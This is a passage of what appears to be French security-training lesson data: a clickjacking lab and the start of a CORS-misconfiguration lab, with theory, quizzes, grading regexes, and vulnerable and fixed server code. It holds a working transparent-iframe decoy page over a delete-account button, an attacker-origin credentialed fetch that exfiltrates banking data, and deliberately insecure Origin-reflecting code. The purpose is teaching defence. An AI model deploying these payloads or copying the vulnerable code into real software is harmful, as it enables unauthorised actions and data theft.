          reponseLegitime: "Page paramètres — aucune iframe tierce détectée.",
        },
        champValidation: "url",
        patternsReussite: ["iframe|leurre|overlay|opacity\\s*[:=]\\s*0"],
        messageSucces:
          "La victime clique « Gagner un iPhone »… en réalité elle vient de valider « Supprimer mon compte » sur LinkedOut, avec sa propre session !",
        donneesExtraites: [
          "Clic capté par l'iframe transparente : opacity:0, z-index supérieur au bouton du jeu",
          "Action exécutée : POST https://linkedout.local/settings/supprimer-compte (session de la victime)",
          "La victime ne voit jamais la page LinkedOut : seule la page leurre reste à l'écran",
          "Aucune alerte navigateur : pour l'application cible, le clic est parfaitement légitime et authentifié",
        ],
        devtools: {
          methode: "GET",
          url: "https://attaque.local/jeu?cible=https://linkedout.local/settings&overlay=btn-danger",
          statutSucces: 200,
          corpsSucces:
            "<!DOCTYPE html>\n<html>\n<body>\n  <h1>Questionnaire express — Gagnez un iPhone 16 !</h1>\n  <button id=\"btn-jeu\" style=\"position:absolute; top:210px; left:60px; z-index:1;\">\n    Valider ma participation\n  </button>\n  <iframe src=\"https://linkedout.local/settings\"\n          style=\"position:absolute; top:197px; left:52px; width:560px; height:72px;\n                 opacity:0; z-index:99;\"></iframe>\n  <!-- l'iframe transparente superpose exactement « Supprimer mon compte » -->\n</body>\n</html>",
          statutEchec: 200,
          corpsEchec:
            "HTTP/1.1 200 OK\nX-Frame-Options: DENY\nContent-Security-Policy: frame-ancestors 'none'\n\n→ le navigateur refuse l'incrustation : l'iframe reste vide, la page leurre ne montre que le bouton du jeu — le clic ne tombe nulle part",
        },
      },
      sousLeCapot: {
        titreMono: "Empilement des couches dans le navigateur de la victime — page leurre attaque.local",
        explication:
          "Le navigateur empile les éléments selon l'ordre du DOM et le z-index : l'iframe transparente de LinkedOut se place AU-DESSUS du bouton du jeu. Le clic — parfaitement réel — tombe dans la page paramètres : pour LinkedOut, un utilisateur authentifié demande la suppression de son compte.",
        lignes: [
          { texte: "// z-index du bouton visible du jeu : 1", type: "commentaire" },
          { texte: "<button id=\"btn-jeu\" style=\"z-index:1\">Gagner un iPhone</button>", type: "normal" },
          { texte: "<iframe src=\"https://linkedout.local/settings\"", type: "injecte" },
          { texte: "      style=\"position:absolute; opacity:0; z-index:99\">", type: "injecte" },
          { texte: "  ↑ iframe INVISIBLE mais AU-DESSUS de tout (z-index:99)", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "La page LinkedOut s'y rend : « Supprimer mon compte » se retrouve exactement sous le curseur", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "→ Clic de la victime → capté par l'iframe → suppression validée avec SA session", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Clickjacking : superposer une intention cachée à un clic visible",
        paragraphs: [
          "Le clickjacking (ou « UI redressing ») repose sur les capacités CSS du navigateur : une page leurre incruste le site cible dans une iframe rendue invisible (opacity:0, z-index élevé, position absolue) et l'aligne au pixel près sur un bouton séduisant. La victime voit « Gagner un iPhone », clique, et son clic tombe dans la page incrustée — avec tous ses cookies et sa session.",
          "Les variantes ont fait leurs preuves : le likejacking (des campagnes massives sur Facebook entre 2008 et 2011 ont généré des millions de « J'aime » involontaires), le cursorjacking (un faux curseur est affiché pendant que le vrai, décalé, reste sous contrôle de l'attaquant), le clickjacking en deux clics (choisir un montant puis confirmer un virement) et le détournement d'écran de consentement OAuth (autoriser une application tierce à l'insu de l'utilisateur).",
          "La parade est entièrement côté serveur : l'en-tête X-Frame-Options: DENY interdit toute incrustation (SAMEORIGIN la réserve à l'auto-incrustation), et la CSP moderne Content-Security-Policy: frame-ancestors 'none' fait la même chose avec plus de granularité ('self' ou une liste d'origins si l'incrustation légitime est nécessaire). Les deux en-têtes se cumulent : les navigateurs récents appliquent la CSP, les anciens le X-Frame-Options. Références : « OWASP Top 10 : A05:2021 – Security Misconfiguration » (l'absence de ces en-têtes est une mauvaise configuration) et « CWE-1021 : Improper Restriction of Rendered UI Layers or Frames ».",
          "Les défenses côté client — scripts « framebusting » qui tentent de sortir la page de l'iframe — sont contournables (attribut sandbox, suppression du script par la page leurre, interruption de chargement) : ne comptez que sur les en-têtes. Vérifiez chaque page sensible individuellement : une seule route sans en-tête suffit pour réouvrir l'attaque.",
        ],
        impact: [
          "Suppression de compte ou résiliation à l'insu de la victime : perte de données irrécupérable et incident RGPD (art. 32, mesures techniques inadaptées — amende encourue jusqu'à 10 M€ ou 2 % du chiffre d'affaires mondial).",
          "Virement à l'insu : en deux clics alignés (montant puis confirmation) — FBI IC3 2024 : 2,77 Md$ de pertes annuelles liées aux fraudes aux transferts, où le clic piégé est un vecteur classique.",
          "Autorisation OAuth à l'insu : consentement d'une application tierce sur la boîte mail de la victime — accès persistant aux messages sans aucun mot de passe volé.",
          "Likejacking historique : des campagnes 2008-2011 ont généré des millions d'interactions frauduleuses sur les grands réseaux sociaux — preuve que l'attaque se prête à l'industrialisation.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — aucune politique d'incrustation (Express)",
            codeVulnere:
              "app.get('/settings', (req, res) => {\n  // TODO CORRIGE : la page accepte d'être affichée dans N'IMPORTE quelle iframe\n  res.render('parametres');\n});",
            titreSecurise: "Sécurisé — X-Frame-Options: DENY + CSP frame-ancestors 'none'",
            codeSecurise:
              "app.use((req, res, next) => {\n  res.set('X-Frame-Options', 'DENY');\n  res.set('Content-Security-Policy', \"frame-ancestors 'none'\");\n  next();\n});\n// variante : helmet.frameguard({ action: 'deny' }) + helmet.contentSecurityPolicy()\n\napp.get('/settings', (req, res) => {\n  res.render('parametres'); // plus aucune iframe tierce possible\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — parametres.php sans en-tête de protection",
            codeVulnere:
              "<?php // parametres.php — TODO CORRIGE : aucune protection contre l'incrustation\n?>\n<h1>Paramètres du compte</h1>\n<button class=\"btn-danger\">Supprimer mon compte</button>",
            titreSecurise: "Sécurisé — en-têtes envoyés avant tout affichage",
            codeSecurise:
              "<?php\n// Interdire l'incrustation : DENY partout, sans exception\nheader('X-Frame-Options: DENY');\nheader(\"Content-Security-Policy: frame-ancestors 'none'\");\n?>\n<h1>Paramètres du compte</h1>\n<button class=\"btn-danger\">Supprimer mon compte</button>",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — Django sans middleware anti-clickjacking",
            codeVulnere:
              "# settings.py — TODO CORRIGE : XFrameOptionsMiddleware absent, CSP absente\nMIDDLEWARE = [\n    'django.middleware.security.SecurityMiddleware',\n    # ... pas de django.middleware.clickjacking.XFrameOptionsMiddleware\n]",
            titreSecurise: "Sécurisé — middleware activé + CSP stricte",
            codeSecurise:
              "# settings.py — protections clickjacking\nMIDDLEWARE = [\n    'django.middleware.security.SecurityMiddleware',\n    'django.middleware.clickjacking.XFrameOptionsMiddleware',\n]\nX_FRAME_OPTIONS = 'DENY'\n\n# django-csp : CSP stricte\nCSP_FRAME_ANCESTORS = (\"'none'\",)",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — Spring Security sans configuration d'en-têtes",
            codeVulnere:
              "// SecurityConfig — TODO CORRIGE : aucune configuration d'en-têtes\n@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.authorizeHttpRequests(auth -> auth.anyRequest().authenticated());\n    return http.build();\n}",
            titreSecurise: "Sécurisé — frameOptions deny + CSP frame-ancestors",
            codeSecurise:
              "@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.authorizeHttpRequests(auth -> auth.anyRequest().authenticated())\n        .headers(h -> h\n            .frameOptions(f -> f.deny()) // X-Frame-Options: DENY\n            .contentSecurityPolicy(csp -> csp.policyDirectives(\"frame-ancestors 'none'\")));\n    return http.build();\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Protégez la page paramètres : refusez toute incrustation en iframe avec X-Frame-Options: DENY et Content-Security-Policy: frame-ancestors 'none'. Les tests vérifient la présence des deux en-têtes et l'absence de politique permissive.",
        codeVulnere: {
          nodejs:
            "app.get('/settings', (req, res) => {\n  // TODO CORRIGE : la page accepte d'être affichée dans N'IMPORTE quelle iframe\n  res.render('parametres');\n});",
          php:
            "<?php // parametres.php — TODO CORRIGE : aucune protection contre l'incrustation\n?>\n<h1>Paramètres du compte</h1>\n<button class=\"btn-danger\">Supprimer mon compte</button>",
          python:
            "# settings.py — TODO CORRIGE : XFrameOptionsMiddleware absent, CSP absente\nMIDDLEWARE = [\n    'django.middleware.security.SecurityMiddleware',\n    # ... pas de django.middleware.clickjacking.XFrameOptionsMiddleware\n]",
          java:
            "// SecurityConfig — TODO CORRIGE : aucune configuration d'en-têtes\n@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.authorizeHttpRequests(auth -> auth.anyRequest().authenticated());\n    return http.build();\n}",
        },
        codeSolution: {
          nodejs:
            "app.use((req, res, next) => {\n  res.set('X-Frame-Options', 'DENY');\n  res.set('Content-Security-Policy', \"frame-ancestors 'none'\");\n  next();\n});\n\napp.get('/settings', (req, res) => {\n  res.render('parametres'); // plus aucune iframe tierce possible\n});",
          php:
            "<?php\n// Interdire l'incrustation : DENY partout, sans exception\nheader('X-Frame-Options: DENY');\nheader(\"Content-Security-Policy: frame-ancestors 'none'\");\n?>\n<h1>Paramètres du compte</h1>\n<button class=\"btn-danger\">Supprimer mon compte</button>",
          python:
            "# settings.py — protections clickjacking\nMIDDLEWARE = [\n    'django.middleware.security.SecurityMiddleware',\n    'django.middleware.clickjacking.XFrameOptionsMiddleware',\n]\nX_FRAME_OPTIONS = 'DENY'\n\n# django-csp : CSP stricte\nCSP_FRAME_ANCESTORS = (\"'none'\",)",
          java:
            "@Bean\nSecurityFilterChain chaine(HttpSecurity http) throws Exception {\n    http.authorizeHttpRequests(auth -> auth.anyRequest().authenticated())\n        .headers(h -> h\n            .frameOptions(f -> f.deny()) // X-Frame-Options: DENY\n            .contentSecurityPolicy(csp -> csp.policyDirectives(\"frame-ancestors 'none'\")));\n    return http.build();\n}",
        },
        tests: {
          nodejs: [
            { description: "En-tête X-Frame-Options: DENY défini", type: "requis", pattern: "X-Frame-Options['\"\\s]*[:,=]\\s*['\"]?DENY" },
            { description: "CSP frame-ancestors 'none' définie", type: "requis", pattern: "frame-ancestors\\s+'none'" },
            { description: "Aucune politique permissive (ALLOW-FROM, ALLOWALL, wildcard)", type: "interdit", pattern: "ALLOW-FROM|ALLOWALL|ALLOW-ALL|frame-ancestors\\s+\\*" },
          ],
          php: [
            { description: "En-tête X-Frame-Options: DENY envoyé", type: "requis", pattern: "header\\s*\\(\\s*['\"]X-Frame-Options:\\s*DENY" },
            { description: "CSP frame-ancestors 'none' envoyée", type: "requis", pattern: "frame-ancestors\\s+'none'" },
            { description: "Aucune politique permissive (ALLOW-FROM, ALLOWALL, wildcard)", type: "interdit", pattern: "ALLOW-FROM|ALLOWALL|ALLOW-ALL|frame-ancestors\\s+\\*" },
          ],
          python: [
            { description: "X_FRAME_OPTIONS = DENY (ou en-tête explicite)", type: "requis", pattern: "X_FRAME_OPTIONS\\s*=\\s*['\"]DENY|X-Frame-Options['\"\\s]*[:,]\\s*['\"]DENY" },
            { description: "CSP frame-ancestors 'none' configurée", type: "requis", pattern: "FRAME_ANCESTORS|frame-ancestors\\s+'none'" },
            { description: "Aucune politique permissive (ALLOW-FROM, ALLOWALL, wildcard)", type: "interdit", pattern: "ALLOW-FROM|ALLOWALL|ALLOW-ALL|frame-ancestors\\s+\\*" },
          ],
          java: [
            { description: "frameOptions deny() configuré (ou en-tête explicite)", type: "requis", pattern: "frameOptions[\\s\\S]*deny\\s*\\(|X-Frame-Options['\"\\s]*[:,]\\s*['\"]DENY" },
            { description: "CSP frame-ancestors 'none' configurée", type: "requis", pattern: "frame-ancestors\\s+'none'" },
            { description: "Aucune politique permissive (ALLOW-FROM, ALLOWALL, wildcard)", type: "interdit", pattern: "ALLOW-FROM|ALLOWALL|ALLOW-ALL|frame-ancestors\\s+\\*" },
          ],
        },
      },
      indices: [
        "LinkedOut n'interdit pas son incrustation dans des iframes tierces : la page paramètres peut être rendue invisible au-dessus de n'importe quel bouton.",
        "Positionnez une iframe de linkedout.local/settings avec position:absolute, opacity:0 et un z-index supérieur au bouton du jeu : le clic de la victime tombera dans l'iframe.",
        "Payload exact : https://attaque.local/jeu?cible=https://linkedout.local/settings&overlay=btn-danger — la page leurre incruste l'iframe transparente alignée sur « Gagner un iPhone » : le clic valide « Supprimer mon compte » avec la session de la victime.",
      ],
      memo:
        "# Mémo — Clickjacking (UI redressing)\n\n## Principe\nUne page leurre superpose, dans une iframe transparente (opacity:0, z-index élevé), la page sensible d'un site où la victime est connectée : le clic destiné au leurre tombe sur le bouton dangereux, avec la session de la victime.\n\n## Variantes\n- **Likejacking** : « J'aime » à l'insu de l'utilisateur (campagnes massives 2008-2011)\n- **Cursorjacking** : faux curseur affiché, vrai curseur décalé\n- **Clickjacking en deux clics** : choix du montant puis confirmation d'un virement\n- **Détournement d'écran de consentement OAuth** : autorisation d'une app tierce à l'insu\n\n## Défense côté serveur (la seule fiable)\n1. **X-Frame-Options: DENY** — refus d'incrustation partout (SAMEORIGIN si l'auto-incrustation est légitime).\n2. **Content-Security-Policy: frame-ancestors 'none'** — équivalent moderne, plus strict et granulaire.\n3. **Cumuler les deux en-têtes** : les navigateurs récents appliquent la CSP, les anciens le X-Frame-Options.\n4. Les scripts « framebusting » côté client sont contournables : ne comptez que sur les en-têtes.\n\n## Références officielles\n> OWASP Top 10 : A05:2021 – Security Misconfiguration\n> CWE-1021 : Improper Restriction of Rendered UI Layers or Frames\n> OWASP Cheat Sheet Series : « Clickjacking Defense Cheat Sheet »\n\n## Réflexe Blue Team\n> Toute page dont l'action peut coûter cher doit refuser l'incrustation : DENY par défaut, exceptions explicites.",
    },
    quiz: [
      {
        question: "Qu'est-ce qui rend le clickjacking possible sur un site cible ?",
        options: [
          "Le site cible autorise son incrustation dans des iframes tierces (absence de X-Frame-Options et de CSP frame-ancestors)",
          "Le cookie de session expire trop vite",
          "La victime navigue sans HTTPS",
          "Le site cible n'a pas de captcha",
        ],
        correctIndex: 0,
        explanation:
          "Sans politique d'incrustation, n'importe quelle page peut afficher le site cible dans une iframe invisible. Les en-têtes X-Frame-Options: DENY et frame-ancestors 'none' sont la protection exclusive du serveur — le JavaScript client est contournable.",
      },
      {
        question: "Pourquoi le clic de la victime n'est-il pas détecté comme suspect ?",
        options: [
          "Le clic est réellement émis par l'utilisateur dans son navigateur : pour l'application cible, tout est légitime et authentifié",
          "L'iframe modifie les journaux du serveur",
          "La victime est déconnectée avant le clic",
          "Le navigateur bloque le JavaScript de la cible",
        ],
        correctIndex: 0,
        explanation:
          "Aucun exploit technique ne s'exécute sur le site cible : c'est un vrai clic, d'un vrai utilisateur authentifié, sur le vrai bouton — simplement superposé à autre chose. Côté serveur, rien ne distingue ce clic d'une action volontaire.",
      },
      {
        question: "Quelle combinaison d'en-têtes bloque l'incrustation dans toutes les iframes tierces ?",
        options: [
          "Content-Security-Policy: frame-ancestors 'none' + X-Frame-Options: DENY en renfort",
          "Access-Control-Allow-Origin: *",
          "X-Content-Type-Options: nosniff",
          "Strict-Transport-Security: max-age=31536000",
        ],
        correctIndex: 0,
        explanation:
          "frame-ancestors 'none' (CSP) est l'interdiction moderne ; X-Frame-Options: DENY couvre les navigateurs plus anciens. Les deux se cumulent — SAMEORIGIN ne bloque que les origines différentes, pas l'auto-incrustation.",
      },
      {
        question: "X-Frame-Options: SAMEORIGIN suffit-il toujours ?",
        options: [
          "Oui, c'est la politique la plus stricte",
          "Non : si le même domaine héberge du contenu utilisateur ou une autre application, l'incrustation same-origin reste possible — frame-ancestors 'none' (ou une liste explicite) est plus strict",
          "Oui, dès lors que HTTPS est activé",
          "Non, SAMEORIGIN est ignoré par tous les navigateurs modernes",
        ],
        correctIndex: 1,
        explanation:
          "SAMEORIGIN autorise l'incrustation par la même origine : un sous-domaine ou une page hébergeant du contenu adversaire peut toujours superposer la page sensible. frame-ancestors 'none' interdit tout, y compris same-origin.",
      },
    ],
  },
  {
    slug: "cors-misconfiguration",
    title: "Mauvaise configuration CORS : Fuite de données inter-domaines",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 12,
    summary:
      "Exploitez un middleware CORS qui reflète n'importe quelle Origin avec credentials : faites lire par votre site le solde authentifié d'une victime, puis corrigez avec une liste blanche stricte et Vary: Origin.",
    content: {
      contexte:
        "« PayFlow » est une API bancaire : soldes, historiques et virements sont servis sur api.payflow.local derrière un cookie de session. Son middleware CORS estime que « tout le monde est ami » : il reflète l'origine entrante dans Access-Control-Allow-Origin et renvoie Access-Control-Allow-Credentials: true. Depuis votre site vol.local, vous allez demander au navigateur d'une victime connectée de vous remettre sa propre réponse PayFlow (environnement 100 % simulé).",
      mission:
        "Depuis vol.local, déclenchez un fetch vers api.payflow.local/accounts avec credentials: 'include' : si le serveur reflète votre Origin, le navigateur vous remet le corps authentifié — solde et historique de la victime.",
      simulation: {
        siteUrl: "https://api.payflow.local/accounts",
        siteTitre: "PayFlow — API comptes",
        siteDescription:
          "API bancaire : soldes et historiques — protégée par l'authentification par cookie, mais pas par CORS.",
        type: "url",
        bouton: "Lancer l'exfiltration",
        url: {
          urlDepart: "https://api.payflow.local/accounts",
          reponseLegitime: "Réponse API — Access-Control-Allow-Origin absent pour cette origine.",
        },
        champValidation: "url",
        patternsReussite: ["origin\\s*[:=]", "vol\\.local|credentials\\s*[:=]\\s*include"],
        messageSucces:
          "Access-Control-Allow-Origin: https://vol.local reflété + Access-Control-Allow-Credentials: true — le navigateur vous livre la réponse authentifiée de la victime !",
        donneesExtraites: [
          "GET https://api.payflow.local/accounts avec le cookie de session de la victime (credentials: 'include')",
          "En-têtes de réponse : Access-Control-Allow-Origin: https://vol.local + Access-Control-Allow-Credentials: true",
          "Solde lu : 24 318,42 € — historique des 30 derniers jours exfiltré (simulation)",
          "L'attaquant lit le corps de la réponse depuis son JavaScript : la Same-Origin Policy a été désactivée par le serveur lui-même",
        ],
        devtools: {
          methode: "GET",
          url: "https://api.payflow.local/accounts (requête cross-origin déclenchée depuis vol.local)",
          statutSucces: 200,
          corpsSucces:
            "HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://vol.local   ← reflété depuis la requête !\nAccess-Control-Allow-Credentials: true\nVary: Origin\n\n{ \"compte\": \"FR76-PAYFLOW-2201\", \"titulaire\": \"Claire Fontaine\",\n  \"solde\": 24318.42, \"historique\": [ { \"date\": \"2025-01-12\", \"libelle\": \"Loyer\", \"montant\": -950.00 }, … ] }\n\n← le navigateur remet le corps au JavaScript de vol.local : la SOP a été désactivée par le serveur",
          statutEchec: 200,
          corpsEchec:
            "HTTP/1.1 200 OK\n(l'origine https://vol.local n'est pas dans la liste blanche)\n\nAccess-Control-Allow-Origin : absent → le navigateur BLOQUE la lecture : fetch lève une TypeError et le JavaScript ne voit jamais le corps de la réponse",
        },
      },
      sousLeCapot: {
        titreMono: "Échange HTTP complet — requête de vol.local vers api.payflow.local",
        explication:
          "Le navigateur attache automatiquement le cookie PayFlow à la requête cross-origin (credentials: 'include') et déclare l'origine de la page appelante dans l'en-tête Origin. Le middleware CORS reflète cette origine et confirme les credentials : le navigateur en conclut que vol.local est autorisé et remet le corps de la réponse authentifiée au JavaScript attaquant.",
        lignes: [
          { texte: "// fetch('https://api.payflow.local/accounts', { credentials: 'include' })", type: "commentaire" },
          { texte: "GET /accounts HTTP/1.1", type: "normal" },
          { texte: "Host: api.payflow.local", type: "normal" },
          { texte: "Origin: https://vol.local", type: "injecte" },
          { texte: "Cookie: session=pf-5510-payflow   ← joint automatiquement par le navigateur", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "HTTP/1.1 200 OK", type: "normal" },
          { texte: "Access-Control-Allow-Origin: https://vol.local   ← REFLÉTÉE depuis la requête !", type: "injecte" },
          { texte: "Access-Control-Allow-Credentials: true           ← le navigateur livrera le corps", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "→ { \"solde\": 24318.42, \"historique\": [...] } lu depuis le JavaScript de vol.local", type: "resultat" },
        ],
      },
      theorie: {
        titre: "CORS : la permission inter-domaines qui ne doit se donner qu'à bon escient",
        paragraphs: [
          "La Same-Origin Policy (SOP) est la protection par défaut du web : le JavaScript d'une origine ne peut pas LIRE une réponse venant d'une autre origine, même si la requête part (les cookies suivent la destination, pas l'appelant). CORS (Cross-Origin Resource Sharing) est le mécanisme par lequel le serveur autorise explicitement des origines tierces via les en-têtes Access-Control-Allow-Origin et Access-Control-Allow-Credentials : c'est une permission accordée par le serveur, jamais un contrôle d'accès.",
          "La faille canonique apparaît avec les credentials : quand le script tierce appelle avec credentials: 'include', le navigateur exige que la réponse porte Access-Control-Allow-Origin égale à l'origine exacte de l'appelant (jamais « * ») et Access-Control-Allow-Credentials: true. Un middleware qui reflète l'Origin entrant (« origin: true », écho de HTTP_ORIGIN, motifs dynamiques trop larges) remplit ces conditions pour N'IMPORTE quel site : le reflet + credentials = lecture authentifiée par un tiers. Références : « OWASP Top 10 : A05:2021 – Security Misconfiguration » et « CWE-942 : Permissive Cross-domain Policies with Untrusted Domains ».",
          "Les requêtes non simples déclenchent d'abord un préflight OPTIONS : le navigateur demande les méthodes et en-têtes autorisés (Access-Control-Allow-Methods/Headers) avant d'envoyer la vraie requête. Un préflight trop généreux (toutes méthodes, tous en-têtes) étend la surface d'attaque ; un Access-Control-Max-Age élevé fige ces permissions côté navigateur. Vérifiez que le préflight refuse les origines non autorisées au même titre que la requête finale.",
          "Le correctif : liste blanche stricte d'origines exactes, jamais de reflet de l'Origin entrant ; credentials uniquement pour les origines sûres ; et Vary: Origin sur les réponses qui dépendent de l'origine — sans lui, un cache HTTP peut servir la réponse (et son en-tête ACAO) d'une origine à une autre, réintroduisant la fuite. Restreignez aussi Access-Control-Allow-Methods/Headers au strict nécessaire.",
        ],
        impact: [
          "IBM Cost of a Data Breach 2024 : 4,88 M$ par intrusion en moyenne — la lecture distante de données authentifiées est un accès initial complet, pas une simple reconnaissance.",
          "RGPD : soldes et historiques bancaires sont des données à caractère personnel — violation notifiable sous 72 h, amende encourue jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Verizon DBIR : les identifiants et sessions volés restent l'un des tout premiers vecteurs d'accès initial (environ 1 intrusion sur 3) — un cookie ou un token lu via CORS appartient à cette famille.",
          "Vol de jetons (JWT, OAuth) présents dans le corps ou les en-têtes : accès persistant jusqu'à expiration de la session — compromission mesurée en semaines ou en mois.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — middleware cors qui reflète toutes les origines",
            codeVulnere:
              "import cors from 'cors';\n\n// Reflète TOUTES les origines et autorise les credentials :\napp.use('/api', cors({ origin: true, credentials: true }));\n\napp.get('/accounts', requireAuth, (req, res) => {\n  res.json(comptesPayflow(req.user.id));\n});",
            titreSecurise: "Sécurisé — liste blanche stricte + Vary: Origin",
            codeSecurise:
              "const originesAutorisees = [\n  'https://app.payflow.local',\n  'https://back-office.payflow.local',\n];\n\napp.use('/api', (req, res, next) => {\n  const origin = req.headers.origin;\n  if (origin && originesAutorisees.includes(origin)) {\n    res.set('Access-Control-Allow-Origin', origin); // liste blanche, jamais le reflet brut\n    res.set('Access-Control-Allow-Credentials', 'true');\n    res.set('Vary', 'Origin'); // cache HTTP correct par origine\n  }\n  next();\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — reflet direct de HTTP_ORIGIN",
            codeVulnere:
              "<?php\n// Reflète l'origine entrante pour tout le monde :\nheader('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);\nheader('Access-Control-Allow-Credentials: true');\n\n$comptes = $payflow->comptes($_SESSION['user_id']);\necho json_encode($comptes);",
            titreSecurise: "Sécurisé — in_array strict sur une liste blanche",
            codeSecurise:
              "<?php\n$originesAutorisees = [\n    'https://app.payflow.local',\n    'https://back-office.payflow.local',\n];\n$origine = $_SERVER['HTTP_ORIGIN'] ?? '';\n\nif (in_array($origine, $originesAutorisees, true)) {\n    header('Access-Control-Allow-Origin: ' . $origine);\n    header('Access-Control-Allow-Credentials: true');\n    header('Vary: Origin');\n}\n\n$comptes = $payflow->comptes($_SESSION['user_id']);\necho json_encode($comptes);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — after_request qui reflète l'Origin",
            codeVulnere:
              "@app.after_request\ndef cors_permissif(response):\n    response.headers['Access-Control-Allow-Origin'] = request.headers.get('Origin', '')\n    response.headers['Access-Control-Allow-Credentials'] = 'true'\n    return response",
            titreSecurise: "Sécurisé — ensemble d'origines autorisées",
            codeSecurise:
              "ORIGINES_AUTORISEES = {\n    'https://app.payflow.local',\n    'https://back-office.payflow.local',\n}\n\n@app.after_request\ndef cors(response):\n    origine = request.headers.get('Origin')\n    if origine in ORIGINES_AUTORISEES:\n        response.headers['Access-Control-Allow-Origin'] = origine\n        response.headers['Access-Control-Allow-Credentials'] = 'true'\n        response.headers['Vary'] = 'Origin'\n    return response",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — filtre qui recopie l'Origin de la requête",
            codeVulnere:
              "@Component\npublic class CorsOuvert extends OncePerRequestFilter {\n    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response,\n            FilterChain chain) throws ServletException, IOException {\n        response.setHeader(\"Access-Control-Allow-Origin\", request.getHeader(\"Origin\"));\n        response.setHeader(\"Access-Control-Allow-Credentials\", \"true\");\n        chain.doFilter(request, response);\n    }\n}",
            titreSecurise: "Sécurisé — registre CORS Spring avec origines explicites",
            codeSecurise:
              "@Configuration\npublic class CorsConfig implements WebMvcConfigurer {\n    @Override\n    public void addCorsMappings(CorsRegistry registry) {\n        registry.addMapping(\"/api/**\")\n            .allowedOrigins(\"https://app.payflow.local\", \"https://back-office.payflow.local\")\n            .allowCredentials(true);\n        // Spring ajoute automatiquement Vary: Origin sur les réponses concernées\n    }\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Corrigez la configuration CORS : remplacez le reflet de l'Origin entrant par une liste blanche stricte d'origines exactes, gardez les credentials uniquement pour ces origines sûres et ajoutez Vary: Origin. Les tests vérifient l'absence de reflet et de wildcard.",
        codeVulnere: {
          nodejs:
            "import cors from 'cors';\n\n// TODO CORRIGE : reflète TOUTES les origines avec credentials\napp.use('/api', cors({ origin: true, credentials: true }));\n\napp.get('/accounts', requireAuth, (req, res) => {\n  res.json(comptesPayflow(req.user.id));\n});",
          php:
            "<?php\n// TODO CORRIGE : reflète l'origine entrante pour tout le monde\nheader('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);\nheader('Access-Control-Allow-Credentials: true');\n\n$comptes = $payflow->comptes($_SESSION['user_id']);\necho json_encode($comptes);",
          python:
            "# TODO CORRIGE : reflète l'Origin entrant avec credentials\n@app.after_request\ndef cors_permissif(response):\n    response.headers['Access-Control-Allow-Origin'] = request.headers.get('Origin', '')\n    response.headers['Access-Control-Allow-Credentials'] = 'true'\n    return response",
          java:
            "// TODO CORRIGE : filtre qui recopie l'Origin de la requête\n@Component\npublic class CorsOuvert extends OncePerRequestFilter {\n    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response,\n            FilterChain chain) throws ServletException, IOException {\n        response.setHeader(\"Access-Control-Allow-Origin\", request.getHeader(\"Origin\"));\n        response.setHeader(\"Access-Control-Allow-Credentials\", \"true\");\n        chain.doFilter(request, response);\n    }\n}",
        },
        codeSolution: {
          nodejs:
            "const originesAutorisees = [\n  'https://app.payflow.local',\n  'https://back-office.payflow.local',\n];\n\napp.use('/api', (req, res, next) => {\n  const origin = req.headers.origin;\n  if (origin && originesAutorisees.includes(origin)) {\n    res.set('Access-Control-Allow-Origin', origin);\n    res.set('Access-Control-Allow-Credentials', 'true');\n    res.set('Vary', 'Origin');\n  }\n  next();\n});",
          php:
            "<?php\n$originesAutorisees = [\n    'https://app.payflow.local',\n    'https://back-office.payflow.local',\n];\n$origine = $_SERVER['HTTP_ORIGIN'] ?? '';\n\nif (in_array($origine, $originesAutorisees, true)) {\n    header('Access-Control-Allow-Origin: ' . $origine);\n    header('Access-Control-Allow-Credentials: true');\n    header('Vary: Origin');\n}",
          python:
            "ORIGINES_AUTORISEES = {\n    'https://app.payflow.local',\n    'https://back-office.payflow.local',\n}\n\n@app.after_request\ndef cors(response):\n    origine = request.headers.get('Origin')\n    if origine in ORIGINES_AUTORISEES:\n        response.headers['Access-Control-Allow-Origin'] = origine\n        response.headers['Access-Control-Allow-Credentials'] = 'true'\n        response.headers['Vary'] = 'Origin'\n    return response",
          java:
            "@Configuration\npublic class CorsConfig implements WebMvcConfigurer {\n    @Override\n    public void addCorsMappings(CorsRegistry registry) {\n        registry.addMapping(\"/api/**\")\n            .allowedOrigins(\"https://app.payflow.local\", \"https://back-office.payflow.local\")\n            .allowCredentials(true);\n        // Spring ajoute automatiquement Vary: Origin\n    }\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucune option origin: true (reflet de toutes les origines)", type: "interdit", pattern: "origin\\s*:\\s*true" },
            { description: "Liste blanche stricte d'origines consultée", type: "requis", pattern: "includes\\s*\\(|originesAutorisees|allowedOrigins|listeBlanche" },
            { description: "Vary: Origin présent (cache HTTP correct)", type: "requis", pattern: "Vary['\"]?\\s*,\\s*['\"]?Origin" },
          ],
          php: [
            { description: "Liste blanche consultée avec in_array strict", type: "requis", pattern: "in_array\\s*\\(" },
            { description: "Aucun reflet direct de $_SERVER['HTTP_ORIGIN'] dans l'en-tête", type: "interdit", pattern: "Allow-Origin:\\s*['\"]\\s*\\.\\s*\\$_SERVER" },
